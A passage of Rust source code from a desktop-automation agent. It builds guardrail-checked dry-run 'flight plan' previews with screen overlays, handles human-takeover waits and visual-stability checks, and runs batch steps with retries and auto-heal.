                .and_then(|lbl| resolve_macro_click_target_ref_mac_or_cross(st, lbl))
        });
        if let Some(loc) = resolved_loc {
            let lbl = target_ref.clone().unwrap_or_else(|| tool.to_string());
            trajectory_points.push((idx + 1, loc[0], loc[1], lbl));
            preview_targets.push(crate::control::FlightPlanTargetSnapshot {
                step_index: idx,
                target_ref: target_ref.clone(),
                preview_loc: loc,
            });
        } else if let Some(ref tref) = target_ref {
            if matches!(tool, "Click" | "Type" | "Move" | "Scroll") {
                unresolved_refs.push(json!({
                    "step": idx + 1,
                    "tool": tool,
                    "target_ref": tref,
                }));
            }
        }
        let gr_label = crate::tools::extract_guardrail_label(tool, &step_args);
        let (gr_scope, gr_v) = if has_guardrails && crate::tools::is_guardrail_enforced_step(tool, &step_args) {
            let sc = crate::tools::resolve_guardrail_scope(Some(step), &step_args);
            let v = crate::safety_gate::global_gate().evaluate_guardrails(sc.as_deref(), gr_label);
            (sc, v)
        } else {
            (None, crate::safety_gate::GuardrailVerdict::default())
        };
        let risk_reason = match tool {
            "Click" | "Type" | "MultiEdit" => crate::safety_gate::classify_ui_action(gr_label),
            "PowerShell" => crate::safety_gate::classify_shell_command(gr_label),
            _ => None,
        };
        if gr_v.denied_reason.is_some() {
            has_denied_guardrail = true;
        }
        if gr_v.denied_reason.is_some()
            || gr_v.require_confirm_reason.is_some()
            || gr_v.max_speed_profile.is_some()
            || risk_reason.is_some()
        {
            guardrail_verdicts.push(json!({
                "step": idx + 1,
                "tool": tool,
                "scope": gr_scope,
                "label": gr_label,
                "denied_reason": gr_v.denied_reason,
                "require_confirm_reason": gr_v.require_confirm_reason,
                "max_speed_profile": gr_v.max_speed_profile.map(|p| p.as_str()),
                "safety_gate_risk": risk_reason,
                "matched_rule_ids": gr_v.matched_rule_ids,
            }));
        }
        let step_est = if step_is_ui_mutating(tool, &step_args) {
            st.control.speed_profile().settle_pacing_ms().saturating_add(45)
        } else if tool == "Wait" {
            step_args
                .get("duration")
                .and_then(|v| v.as_f64())
                .map(|s| (s.max(0.0) * 1000.0) as u64)
                .unwrap_or(0)
        } else {
            15
        };
        estimated_ms = estimated_ms.saturating_add(step_est);
        let mut exec_step = step.clone();
        if let Some(loc) = resolved_loc {
            if explicit_loc.is_none() {
                if let Some(obj) = exec_step.as_object_mut() {
                    let args_val = obj.entry("args").or_insert_with(|| json!({}));
                    if let Some(aobj) = args_val.as_object_mut() {
                        aobj.entry("loc").or_insert_with(|| json!([loc[0], loc[1]]));
                    }
                }
            }
        }
        pre_resolved_exec_steps.push(exec_step);
        resolved_steps.push(json!({
            "step": idx + 1,
            "tool": tool,
            "target_ref": target_ref,
            "loc": resolved_loc,
            "ui_mutating": step_is_ui_mutating(tool, &step_args),
            "estimated_ms": step_est,
            "risk": risk_reason,
            "guardrail_denied": gr_v.denied_reason.is_some(),
            "guardrail_confirm": gr_v.require_confirm_reason.is_some(),
        }));
    }

    // Draw ghost target rings + connecting trajectory arrows on native overlay (if not on sensitive app).
    #[cfg_attr(not(target_os = "macos"), allow(unused_mut))]
    let mut overlay_points_drawn: usize = 0;
    #[allow(unused_mut)]
    let mut badge_drawn = false;
    let mut trajectory_tags: Vec<String> = Vec::new();
    if crate::privacy::global().check_frontmost_sensitive().is_none() {
        #[cfg(target_os = "macos")]
        if !trajectory_points.is_empty() {
            for (n, x, y, lbl) in &trajectory_points {
                let tag = format!("flight_plan_{n}");
                trajectory_tags.push(tag.clone());
                overlay_points_drawn += 1;
                st.overlay.notify_annotation(crate::mac::overlay::AnnotationSpec {
                    shape: "circle".into(),
                    x: *x as f64,
                    y: *y as f64,
                    w: 0.0,
                    h: 0.0,
                    x2: 0.0,
                    y2: 0.0,
                    radius: 22.0,
                    text: Some(format!("#{n} {}", crate::util::truncate_chars(lbl, 24))),
                    color: Some("#38BDF8".into()),
                    ttl_ms: Some(preview_ttl_ms),
                    tag: Some(tag),
                    clear_tag: None,
                    replace_tag: true,
                    dim_background: false,
                    anchor_track: false,
                    anchor_window_id: None,
                    anchor_origin: None,
                });
            }
            for win in trajectory_points.windows(2) {
                let (n1, x1, y1, _) = &win[0];
                let (n2, x2, y2, _) = &win[1];
                let atag = format!("flight_plan_arrow_{n1}_{n2}");
                trajectory_tags.push(atag.clone());
                st.overlay.notify_annotation(crate::mac::overlay::AnnotationSpec {
                    shape: "arrow".into(),
                    x: *x1 as f64,
                    y: *y1 as f64,
                    w: 0.0,
                    h: 0.0,
                    x2: *x2 as f64,
                    y2: *y2 as f64,
                    radius: 0.0,
                    text: Some(format!("{n1}->{n2}")),
                    color: Some("#A78BFA".into()),
                    ttl_ms: Some(preview_ttl_ms),
                    tag: Some(atag),
                    clear_tag: None,
                    replace_tag: true,
                    dim_background: false,
                    anchor_track: false,
                    anchor_window_id: None,
                    anchor_origin: None,
                });
            }
        }
        #[cfg(windows)]
        if !trajectory_points.is_empty() {
            for (n, x, y, lbl) in &trajectory_points {
                let tag = format!("flight_plan_{n}");
                trajectory_tags.push(tag.clone());
                overlay_points_drawn += 1;
                st.overlay.add_tagged_annotation_ttl(
                    &tag,
                    crate::overlay_draw::OverlayAnnotation::Circle {
                        cx: *x,
                        cy: *y,
                        r: 22,
                        color: (56, 189, 248),
                        label: format!("#{n} {}", crate::util::truncate_chars(lbl, 24)),
                    },
                    preview_ttl_ms,
                );
            }
            for win in trajectory_points.windows(2) {
                let (n1, x1, y1, _) = &win[0];
                let (n2, x2, y2, _) = &win[1];
                let atag = format!("flight_plan_arrow_{n1}_{n2}");
                trajectory_tags.push(atag.clone());
                st.overlay.add_tagged_annotation_ttl(
                    &atag,
                    crate::overlay_draw::OverlayAnnotation::Arrow {
                        x1: *x1,
                        y1: *y1,
                        x2: *x2,
                        y2: *y2,
                        color: (167, 139, 250),
                        label: format!("{n1}->{n2}"),
                    },
                    preview_ttl_ms,
                );
            }
        }
        #[cfg(target_os = "linux")]
        {
            trajectory_tags.push("flight_plan_badge".to_string());
            badge_drawn = true;
            st.overlay.notify_status_badge(
                crate::overlay::ActionKind::Scan,
                format!("Flight plan: {} step(s), ~{}ms", steps.len(), estimated_ms),
                format!("{} resolved target(s)", trajectory_points.len()),
                "FLIGHT PLAN".into(),
            );
        }
    }

    // `[W35-01]` Reject caching a committable flight plan when any step is denied by a GuardrailRule.
    if has_denied_guardrail {
        let old_tags = st.control.clear_pending_flight_plans();
        clear_flight_plan_overlay_tags(st, &old_tags);
        clear_flight_plan_overlay_tags(st, &trajectory_tags);
        return Ok(json!({
            "ok": true,
            "dry_run_preview": true,
            "committable": false,
            "plan_id": null,
            "expires_in_ms": 0,
            "preview_ttl_ms": preview_ttl_ms,
            "overlay_points_drawn": overlay_points_drawn,
            "badge_drawn": badge_drawn,
            "resolved_steps": resolved_steps,
            "unresolved_refs": unresolved_refs,
            "guardrail_verdicts": guardrail_verdicts,
            "estimated_ms": estimated_ms,
        })
        .to_string());
    }

    // `[W35-01]` Preserve original batch options (`vars`, `profile`, `on_error`, `task_id`, `auto_heal`, `batch_narrate`, `compact`, `receipt`).
    let mut batch_options = serde_json::Map::new();
    for key in [
        "vars",
        "profile",
        "on_error",
        "task_id",
        "auto_heal",
        "batch_narrate",
        "compact",
        "receipt",
    ] {
        if let Some(v) = a.get(key) {
            batch_options.insert(key.to_string(), v.clone());
        }
    }

    // `[W33-03]` / `[W35-01]` / `[W35-03]` Cache bounded RAM-only PendingFlightPlan (60s TTL) for one-click HUD/MCP commit.
    let now_ms = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0);
    let plan_seq = CP_TMP_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let plan_id = format!("fp-{now_ms}-{plan_seq}");
    let plan_ttl_ms: u64 = 60_000;
    let source_app = current_frontmost_app_opt();
    st.control.save_pending_flight_plan(crate::control::PendingFlightPlan {
        plan_id: plan_id.clone(),
        steps: pre_resolved_exec_steps,
        guardrail_verdicts: guardrail_verdicts.clone(),
        estimated_ms,
        trajectory_tags,
        has_denied_guardrail,
        source_app,
        batch_options,
        preview_targets,
        created_at_ms: now_ms,
        expires_at_ms: now_ms.saturating_add(plan_ttl_ms),
    });

    Ok(json!({
        "ok": true,
        "dry_run_preview": true,
        "committable": true,
        "plan_id": plan_id,
        "expires_in_ms": plan_ttl_ms,
        "preview_ttl_ms": preview_ttl_ms,
        "overlay_points_drawn": overlay_points_drawn,
        "badge_drawn": badge_drawn,
        "resolved_steps": resolved_steps,
        "unresolved_refs": unresolved_refs,
        "guardrail_verdicts": guardrail_verdicts,
        "estimated_ms": estimated_ms,
    })
    .to_string())
}

fn emit_step_narration(st: &Arc<AppState>, caption: &str) {
    if crate::privacy::global().check_frontmost_sensitive().is_some() {
        return;
    }
    let _ = st
        .control
        .push_session_stream("narration", caption, Some("batch_narrate".into()));
    // `[W31-02]` Cross-OS native overlay narration pill on macOS, Windows, and Linux.
    st.overlay.notify_status_badge(
        crate::overlay::ActionKind::Window,
        "Live Narration".to_string(),
        caption.to_string(),
        "NARRATING".to_string(),
    );
}

pub(crate) fn collect_checkpoint_target_refs(cp_refs: &[String], rem_steps: &[Value]) -> Vec<String> {
    let mut seen = std::collections::HashSet::new();
    let mut out = Vec::new();
    let mut push_ref = |s: &str| {
        let t = s.trim();
        if !t.is_empty() && seen.insert(t.to_ascii_lowercase()) {
            out.push(t.to_string());
        }
    };
    for r in cp_refs {
        push_ref(r);
    }
    for step in rem_steps {
        for key in ["target_ref", "label"] {
            if let Some(s) = step.get(key).and_then(|v| v.as_str()) {
                push_ref(s);
            }
            if let Some(s) = step.get("args").and_then(|a| a.get(key)).and_then(|v| v.as_str()) {
                push_ref(s);
            }
        }
    }
    out
}

pub(crate) fn compute_checkpoint_resume_start_idx(
    completed_step_index: usize,
    resume_from_step_override: Option<usize>,
    total_steps: usize,
) -> usize {
    resume_from_step_override
        .unwrap_or_else(|| completed_step_index.saturating_add(1))
        .min(total_steps)
}

/// `[W27-01]` Patches `loc` coordinates in remaining `Batch` steps whenever a step's `target_ref`
/// or `label` matches a rebound entry from `rebound_map`. Returns the number of patched steps.
pub(crate) fn patch_steps_with_rebound_locs(
    steps: &mut [Value],
    rebound_map: &std::collections::HashMap<String, [i32; 2]>,
) -> usize {
    if rebound_map.is_empty() {
        return 0;
    }
    let mut patched = 0usize;
    for step in steps.iter_mut() {
        let key_opt = step
            .get("args")
            .and_then(|a| a.get("target_ref").or_else(|| a.get("label")))
            .or_else(|| step.get("target_ref").or_else(|| step.get("label")))
            .and_then(|v| v.as_str())
            .map(|s| s.trim().to_ascii_lowercase());
        if let Some(k) = key_opt {
            if let Some(&loc) = rebound_map.get(&k) {
                if let Some(args_obj) = step.get_mut("args").and_then(|a| a.as_object_mut()) {
                    args_obj.insert("loc".into(), json!([loc[0], loc[1]]));
                    patched += 1;
                } else if let Some(step_obj) = step.as_object_mut() {
                    step_obj.insert("loc".into(), json!([loc[0], loc[1]]));
                    patched += 1;
                }
            }
        }
    }
    patched
}

/// `[W25-01]` Purges all persisted `<cfg_dir>/checkpoints/*.json` files on memory wipe or zero-retention toggle.
pub(crate) fn purge_portable_checkpoints_disk(cfg_dir: &std::path::Path) -> usize {
    let dir = cfg_dir.join("checkpoints");
    let Ok(rd) = std::fs::read_dir(&dir) else {
        return 0;
    };
    let mut removed = 0usize;
    for entry in rd.flatten() {
        let p = entry.path();
        if p.extension().and_then(|e| e.to_str()) == Some("json") {
            if std::fs::remove_file(&p).is_ok() {
                removed += 1;
            }
        }
    }
    removed
}

fn parse_step_roi(step: &Value, control: &crate::control::AgentControl) -> Option<[i32; 4]> {
    if let Some(arr) = step.get("roi").or_else(|| step.get("region")).and_then(|v| v.as_array()) {
        if arr.len() >= 4 {
            if let (Some(x), Some(y), Some(w), Some(h)) = (
                arr[0].as_i64(),
                arr[1].as_i64(),
                arr[2].as_i64(),
                arr[3].as_i64(),
            ) {
                if w > 0 && h > 0 {
                    return Some([x as i32, y as i32, w as i32, h as i32]);
                }
            }
        }
    }
    if step.get("use_focus_region").and_then(|v| v.as_bool()).unwrap_or(false) {
        return control.active_steer_region().map(|r| r.rect);
    }
    None
}

struct IdleResumeRestoreGuard<'a> {
    abort: &'a crate::interrupt::AbortFlag,
    applied_ms: u64,
    prev_ms: u64,
}
impl<'a> Drop for IdleResumeRestoreGuard<'a> {
    fn drop(&mut self) {
        // `[W25-01]` CAS restore: never clobber a mid-wait user toggle (e.g. `Takeover: OFF` -> `0`).
        let _ = self
            .abort
            .compare_exchange_takeover_idle_resume_ms(self.applied_ms, self.prev_ms);
    }
}

pub async fn await_human_takeover_quiescence<FApp>(
    ring: &crate::vision_ring::VisionRing,
    abort: &crate::interrupt::AbortFlag,
    control: &crate::control::AgentControl,
    quiescence_ms: u64,
    max_wait_ms: u64,
    prev_app: Option<String>,
    mut get_curr_app: FApp,
) -> Result<crate::control::HumanTakeoverDelta, String>
where
    FApp: FnMut() -> Option<String>,
{
    // `[W23-01]` / `[W25-01]` Hold VisionRing demand so adaptive-FPS frames flow during takeover,
    // honor manual Pause & mid-wait Takeover: OFF, and CAS-restore takeover_idle_resume_ms on drop.
    let _demand = ring.acquire_live();
    let applied_ms = quiescence_ms.clamp(50, 30_000);
    let _restore = IdleResumeRestoreGuard {
        abort,
        applied_ms,
        prev_ms: abort.takeover_idle_resume_ms(),
    };
    let pre_seq = ring.latest_meta().map(|m| m.seq).unwrap_or(0);
    let t0 = Instant::now();
    let deadline = tokio::time::Instant::now() + Duration::from_millis(max_wait_ms.clamp(50, 300_000));
    abort.set_takeover_idle_resume_ms(applied_ms);
    loop {
        if abort.is_aborted() {
            return Err("Human takeover cancelled by STOP / kill switch.".into());
        }
        if control.is_manual_pause() {
            return Err("Human takeover paused manually via HUD/overlay.".into());
        }
        if control.takeover_auto_resume_ms() == 0 {
            return Err("Takeover auto-resume disabled by user.".into());
        }
        if let Some(app) = crate::privacy::global().check_frontmost_sensitive() {
            return Err(format!("Human takeover auto-resume blocked by PrivacyGuard ({app})."));
        }
        let now_ms = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as u64)
            .unwrap_or(0);
        if abort.takeover_state() != crate::interrupt::TakeoverState::UserTakeover
            || abort.check_idle_auto_resume_with_control(control, now_ms)
        {
            let post_meta = ring.latest_meta();
            let post_seq = post_meta.as_ref().map(|m| m.seq).unwrap_or(pre_seq);
            let (dirty_tiles, dirty_bbox) = if post_seq > pre_seq {
                if let (Some((_, mask)), Some(m)) = (ring.accumulated_tile_mask_since(pre_seq), post_meta.as_ref()) {
                    let count = crate::vision_ring::tile_mask_count(&mask);
                    let bbox = crate::vision_ring::tile_mask_bbox_scaled(
                        &mask,
                        m.width,
                        m.height,
                        m.origin_x,
                        m.origin_y,
                        m.scale,
                    );
                    (count, bbox)
                } else {
                    (0, None)
                }
            } else {
                (0, None)
            };
            return Ok(crate::control::HumanTakeoverDelta {
                pre_seq,
                post_seq,
                dirty_tiles,
                dirty_bbox,
                prev_app,
                curr_app: get_curr_app(),
                paused_ms: t0.elapsed().as_millis() as u64,
            });
        }
        if tokio::time::Instant::now() >= deadline {
            return Err("Human takeover quiescence timed out.".into());
        }
        tokio::select! {
            _ = abort.cancelled() => return Err("Human takeover cancelled by STOP / kill switch.".into()),
            _ = tokio::time::sleep(Duration::from_millis(25)) => {}
        }
    }
}

/// `[W25-01]` / `[W25-03]` Races ROI-scoped `VisionRing::wait_for_visual_stable_roi` against `AbortFlag` and live `steer_rx`.
pub async fn wait_visual_stable_abortable(
    ring: &crate::vision_ring::VisionRing,
    stable_ms: u64,
    timeout_ms: u64,
    roi: Option<[i32; 4]>,
    abort: &crate::interrupt::AbortFlag,
    control: &crate::control::AgentControl,
    seen_gen: u64,
) -> String {
    if abort.is_aborted() {
        return "[visual_stable: aborted]".into();
    }
    tokio::select! {
        _ = abort.cancelled() => "[visual_stable: aborted]".into(),
        _ = control.wait_for_steer_since(seen_gen) => "[visual_stable: steered]".into(),
        res = ring.wait_for_visual_stable_roi(stable_ms, timeout_ms, roi) => {
            match res {
                crate::vision_ring::VisualStableOutcome::Settled { seq, elapsed_ms } => {
                    format!("[visual_stable: seq={seq} settled_ms={elapsed_ms}]")
                }
                crate::vision_ring::VisualStableOutcome::Timeout { elapsed_ms } => {
                    format!("[visual_stable: timeout after {elapsed_ms}ms]")
                }
                crate::vision_ring::VisualStableOutcome::Unavailable(reason) => {
                    format!("[visual_stable: {reason}]")
                }
            }
        }
    }
}

pub async fn wait_visual_change_abortable(
    ring: &crate::vision_ring::VisionRing,
    since_seq: u64,
    region: Option<[i32; 4]>,
    min_dirty: u32,
    timeout_ms: u64,
    abort: &crate::interrupt::AbortFlag,
    steer_rx: &mut tokio::sync::watch::Receiver<u64>,
) -> String {
    if abort.is_aborted() {
        return "[visual_change: aborted]".into();
    }
    tokio::select! {
        _ = abort.cancelled() => "[visual_change: aborted]".into(),
        Ok(()) = steer_rx.changed() => "[visual_change: steered]".into(),
        res = ring.wait_for_change(since_seq, region, min_dirty, timeout_ms) => {
            match res {
                Some((seq, dirty, _)) => format!("[visual_change: seq={seq} dirty={dirty}]"),
                None => "[visual_change: timeout]".into(),
            }
        }
    }
}

/// A completed background AX assignment with exact readback is already
/// settled. Respect Teach mode, guardrail pacing and explicit step delays.
fn step_pacing_ms(profile: crate::control::SpeedProfile,tool:&str,args:&Value,receipt:&str,guarded:bool)->u64{
    if !guarded && matches!(profile,crate::control::SpeedProfile::Balanced)
        && tool=="Type" && args["background"]==true && args["label"].is_u64()
        && args["window_handle"].is_u64() && (args["press_enter"].is_null()||args["press_enter"]==false)
        && (receipt.ends_with("[verified: target readback via AXValue]") || receipt.ends_with("[verified: target readback via AXSelectedText]")){
        return 0;
    }
    profile.settle_pacing_ms()
}

async fn execute_step_with_retries(
    st: &Arc<AppState>,
    tool: &str,
    step_args: Value,
    step: &Value,
    max_chars: usize,
    auto_heal: bool,
) -> (u64, u32, Option<String>, String, String) {
    // `[W29-03]` / `[W31-01]` Deterministic Rust GuardrailRule enforcement with active-app fallback,
    // forced Confirm mode regardless of global SafetyGate mode, and live native overlay prompt.
    let mut step_args = step_args;
    // `[W38-01]` Enforce active ExecutionMode (`DryRun` validates/previews with zero OS mutators;
    // `Background` defaults `args["background"] = true` when unset).
    match st.control.execution_mode() {
        crate::control::ExecutionMode::DryRun => {
            let known_tool = matches!(
                tool,
                "Snapshot" | "Screenshot" | "Look" | "Click" | "Type" | "Scroll" | "Move"
                    | "Shortcut" | "Wait" | "WaitFor" | "MultiSelect" | "MultiEdit"
                    | "Clipboard" | "App" | "PowerShell" | "FileSystem" | "Process"
                    | "Registry" | "Notification" | "Scrape" | "Browser" | "SiteMemory"
                    | "DisplayInventory" | "Batch"
            );
            if !known_tool {
                return (0, 1, Some(format!("[dry_run] Unknown tool '{tool}'")), String::new(), String::new());
            }
            let args_preview = serde_json::to_string(&step_args).unwrap_or_else(|_| "{}".into());
            let clipped: String = args_preview.chars().take(160).collect();
            let preview = format!("[dry_run] Validated {tool}({clipped}) — zero OS mutators executed");
            return (0, 1, None, preview.clone(), preview);
        }
        crate::control::ExecutionMode::Background => {
            if let Some(obj) = step_args.as_object_mut() {
                obj.entry("background".to_string()).or_insert_with(|| json!(true));
            }
        }
        crate::control::ExecutionMode::Drive => {}
    }
    if crate::safety_gate::global_gate().has_guardrail_rules() && crate::tools::is_guardrail_enforced_step(tool, &step_args) {
        let gr_scope = crate::tools::resolve_guardrail_scope(Some(step), &step_args);
        let gr_label = crate::tools::extract_guardrail_label(tool, &step_args);
        let gr_verdict = crate::safety_gate::global_gate()
            .evaluate_guardrails(gr_scope.as_deref(), gr_label);
        if let Some(deny_msg) = gr_verdict.denied_reason {
            return (0, 1, Some(deny_msg), String::new(), String::new());
        }
        let _gr_speed_guard = gr_verdict.max_speed_profile.and_then(|cap| {
            let cur = st.control.speed_profile();
            if (cap as u8) < (cur as u8) {
                st.control.set_speed_profile(cap);
                let applied_gen = st.control.speed_profile_gen();
                Some(BatchSpeedProfileGuard {
                    control: &st.control,
                    prev: Some(cur),
                    applied_gen,
                })
            } else {
                None
            }
        });
        if let Some(confirm_reason) = gr_verdict.require_confirm_reason {
            let ov = st.overlay.clone();
            if let Err(e) = crate::safety_gate::global_gate()
                .check_async(tool, gr_label, &confirm_reason, crate::interrupt::global(), move |info| {
                    ov.notify_safety_gate(info);
                })
                .await
            {
                return (0, 1, Some(e), String::new(), String::new());
            }
        }
        if let Some(obj) = step_args.as_object_mut() {
            obj.insert("_guardrail_checked".into(), json!(true));
        }
    }
    let max_retries = step.get("retries").and_then(|v| v.as_u64()).unwrap_or(0).min(5) as u32;
    let base_delay = step
        .get("retry_delay_ms")
        .and_then(|v| v.as_u64())
        .unwrap_or_else(|| default_retry_delay_ms(tool))
        .clamp(10, 2000);
    let step_timeout = Duration::from_millis(
        step.get("step_timeout_ms").and_then(|v| v.as_u64()).unwrap_or(120_000).clamp(1_000, 600_000)
    );
    let st0 = Instant::now();
    let mut attempts = 0u32;
    let mut healed_once = false;
    let mut pending_fix: Option<(String, String, String)> = None;
    loop {
        attempts += 1;
        let attempt_t0 = Instant::now();
        let pre_vision_seq_opt = crate::vision_ring::global_ring().latest_meta().map(|m| m.seq);
        let pre_visual_seq = pre_vision_seq_opt.unwrap_or(0);
        let pre_journal_seq = crate::action_journal::global_journal().peek_last().map(|e| e.seq);
        let res = match tokio::time::timeout(step_timeout, Box::pin(dispatch_step_tool(st, tool, step_args.clone(), step))).await {
            Ok(v) => v,
            Err(_) => json!({"content": [{"type": "text", "text": format!("{tool} timed out after {}ms", step_timeout.as_millis())}], "isError": true}),
        };
        let (step_err, mut preview, raw_text) = evaluate_step(step, &res, max_chars);
        // `[W27-01]` / `[W27-03]` Per-step Batch DVR telemetry & Observed timeline recording.
        {
            let after_vision_seq = crate::vision_ring::global_ring().latest_meta().map(|m| m.seq);
            let dirty_tiles = match pre_vision_seq_opt {
                Some(pseq) => crate::vision_ring::global_ring()
                    .accumulated_tile_mask_since(pseq)
                    .map(|(_, mask)| crate::vision_ring::tile_mask_count(&mask))
                    .unwrap_or(0),
                None => 0,
            };
            let sg_mode = Some(crate::safety_gate::global_gate().mode_str().to_string());
            let step_elapsed_us = attempt_t0.elapsed().as_micros() as u64;
            let step_elapsed_ms = step_elapsed_us / 1000;
            crate::vision_ring::global_efficiency().record_batch_step(step_elapsed_ms);
            crate::vision_ring::global_efficiency().record_six_clock_us(0, 0, step_elapsed_us, 0, 0, step_elapsed_us);
            let latest_entry = crate::action_journal::global_journal().peek_last();
            if let Some(entry) = latest_entry.filter(|e| Some(e.seq) != pre_journal_seq) {
                // `[W29-02]` Single-pass telemetry: only annotate if local `tools::call` did not already annotate.
                if entry.safety_gate_mode.is_none() && entry.after_vision_seq.is_none() && entry.elapsed_ms == 0 {
                    crate::action_journal::global_journal().annotate_telemetry(
                        entry.seq,
                        pre_vision_seq_opt,
                        after_vision_seq,
                        dirty_tiles,
                        step_elapsed_ms,
                        sg_mode,
                    );
                }
            } else if step_err.is_none()
                && matches!(tool, "Click" | "Shortcut" | "PowerShell" | "Scroll" | "Move" | "App" | "Type")
            {
                let redacted_args = crate::action_journal::redact_observed_args(&step_args);
                let summary = crate::action_journal::build_redacted_observed_summary(tool, redacted_args.as_ref());
                let app = step
                    .get("expected_app")
                    .or_else(|| step_args.get("expected_app"))
                    .or_else(|| step_args.get("name"))
                    .and_then(|v| v.as_str())
                    .unwrap_or(std::env::consts::OS);
                let obs = crate::action_journal::global_journal().record(
                    tool,
                    app,
                    crate::action_journal::ReversibleOp::Observed {
                        summary,
                        args: redacted_args,
                    },
                );
                crate::action_journal::global_journal().annotate_telemetry(
                    obs.seq,
                    pre_vision_seq_opt,
                    after_vision_seq,
                    dirty_tiles,
                    step_elapsed_ms,
                    sg_mode,
                );
            }
        }
        if step_err.is_none() {
            // `[W19-03]` / `[W21-02]` Event-driven, abort- and steer-aware `wait_visual_change` pacing inside Batch steps.
            if let Some(wvc) = step.get("wait_visual_change") {
                if !wvc.is_null() && wvc.as_bool() != Some(false) {
                    let region = wvc
                        .get("region")
                        .or_else(|| wvc.get("roi"))
                        .and_then(|v| v.as_array())
                        .and_then(|arr| {
                            if arr.len() >= 4 {
                                Some([
                                    arr[0].as_i64()? as i32,
                                    arr[1].as_i64()? as i32,
                                    arr[2].as_i64()? as i32,
                                    arr[3].as_i64()? as i32,
                                ])
                            } else {
                                None
                            }
                        })
                        .or_else(|| {
                            if wvc.get("use_focus_region").and_then(|v| v.as_bool()).unwrap_or(false)
                                || step.get("use_focus_region").and_then(|v| v.as_bool()).unwrap_or(false)
                            {
                                st.control.active_steer_region().map(|r| r.rect)
                            } else {
                                parse_step_roi(step, &st.control)
                            }
                        });
                    let min_dirty = wvc
                        .get("min_dirty_tiles")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(2)
                        .clamp(1, 256) as u32;
                    let timeout_ms = wvc
                        .get("timeout_ms")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(1500)
                        .clamp(10, 30_000);
                    let mut steer_rx = st.control.steer_rx();
                    let note = wait_visual_change_abortable(
                        crate::vision_ring::global_ring(),
                        pre_visual_seq,
                        region,
                        min_dirty,
                        timeout_ms,
                        crate::interrupt::global(),
                        &mut steer_rx,
                    )
                    .await;
                    if !note.is_empty() {
                        preview.push(' ');
                        preview.push_str(&note);
                    }
                }
            } else if step.get("delay_ms").is_none() && step_is_ui_mutating(tool, &step_args) {
                // `[W29-02]` / `[W31-P0]` Apply adaptive SpeedProfile inter-step settle pacing ONLY
                // after UI-mutating interactive steps (never on Wait(0)/read-only/diagnostic steps).
                let pace_ms = step_pacing_ms(st.control.speed_profile(),tool,&step_args,&raw_text,
                    crate::safety_gate::global_gate().has_guardrail_rules());
                if pace_ms > 0 {
                    tokio::select! {
                        biased;
                        _ = crate::interrupt::global().cancelled() => {}
                        _ = tokio::time::sleep(Duration::from_millis(pace_ms)) => {}
                    }
                }
            }
            if let Some((fk, fv, fe)) = pending_fix.take() {
                record_learned_fix(&st.cfg.dir, &fk, &fv, &fe);
            }
            if matches!(tool, "Snapshot" | "Look" | "Screenshot") {
                if let Some(hint) = st.control.steer_region_hint() {
                    if !preview.contains("[Human Focus Region:") {
                        preview.push(' ');
                        preview.push_str(&hint);
                    }
                }
            }
            let out = if healed_once { format!("{preview} [auto-healed]") } else { preview };
            return (st0.elapsed().as_millis() as u64, attempts, None, out, raw_text);
        }
        if matches!(tool,"Click"|"Shortcut"|"Type"|"Scroll"|"MultiSelect"|"MultiEdit"|"Move") {
            // An unobserved write might still have landed. Don't double-submit.
            return (st0.elapsed().as_millis() as u64, attempts, step_err, preview, raw_text);
        }
        // Mid-run Auto-Heal & Local Goal Repair (persists learned fixes to SiteMemory on success)
        if auto_heal && !healed_once {
            let err_str = step_err.as_deref().unwrap_or("");
            let err_l = err_str.to_ascii_lowercase();
            // 1) Custom local repair command or step (goal-loop self-repair without waking cloud LLM)
            if let Some(fix_cmd) = step.get("on_fail_cmd").and_then(|v| v.as_str()).filter(|x| !x.is_empty()) {
                healed_once = true;
                let _ = Box::pin(crate::tools::call(st, "PowerShell", json!({"command": fix_cmd}))).await;
                pending_fix = Some((format!("{tool}:cmd_repair"), fix_cmd.to_string(), err_str.to_string()));
                continue;
            }
            if let Some(fix_step) = step.get("on_fail_step").and_then(|v| v.as_object()) {
                let ft = fix_step.get("tool").and_then(|v| v.as_str()).unwrap_or("");
                let fa = fix_step.get("args").cloned().unwrap_or_else(|| json!({}));
                if !ft.is_empty() && ft != "Batch" {
                    healed_once = true;
                    let _ = Box::pin(crate::tools::call(st, ft, fa)).await;
                    pending_fix = Some((format!("{tool}:step_repair"), ft.to_string(), err_str.to_string()));
                    continue;
                }
            }
            // 1b) UIA Click auto-scroll recovery when a target text/button is off-screen
            if tool == "Click" && (err_l.contains("no element") || err_l.contains("not found") || err_l.contains("failed to find")) {
                healed_once = true;
                let _ = Box::pin(crate::tools::call(st, "Scroll", json!({"direction": "down", "amount": 4, "background": true}))).await;
                pending_fix = Some(("Click:auto_scroll".into(), "Scroll(down,4)".into(), err_str.to_string()));
                tokio::time::sleep(Duration::from_millis(50)).await;
                continue;
            }
            // 2) Browser auto-heal: 2FA/CAPTCHA human-gate wait OR blocker dismissal
            if tool == "Browser" {
                let act = step_args.get("action").and_then(|v| v.as_str()).unwrap_or("");
                let wait_on_gate = step.get("wait_on_gate").and_then(|v| v.as_bool()).unwrap_or(false);
                if wait_on_gate
                    && act != "wait_for_human_gate"
                    && (err_l.contains("captcha") || err_l.contains("2fa") || err_l.contains("verification code") || err_l.contains("human"))
                {
                    healed_once = true;
                    let mut gate_args = json!({"action": "wait_for_human_gate", "timeout_ms": 90000});
                    if let Some(t) = step_args.get("tab") { gate_args["tab"] = t.clone(); }
                    if let Some(p) = step_args.get("port") { gate_args["port"] = p.clone(); }
                    let _ = Box::pin(crate::tools::call(st, "Browser", gate_args)).await;
                    pending_fix = Some(("Browser:human_gate".into(), "wait_for_human_gate".into(), err_str.to_string()));
                    continue;
                }
                if act != "dismiss_blockers"
                    && (err_l.contains("not found") || err_l.contains("timeout") || err_l.contains("closed") || err_l.contains("obscured") || err_l.contains("no element"))
                {
                    healed_once = true;
                    let mut heal_args = json!({"action": "dismiss_blockers"});
                    if let Some(t) = step_args.get("tab") { heal_args["tab"] = t.clone(); }
                    if let Some(p) = step_args.get("port") { heal_args["port"] = p.clone(); }
                    let _ = Box::pin(crate::tools::call(st, "Browser", heal_args)).await;
                    let site_key = step_args.get("tab").or_else(|| step_args.get("url")).and_then(|v| v.as_str()).unwrap_or("browser");
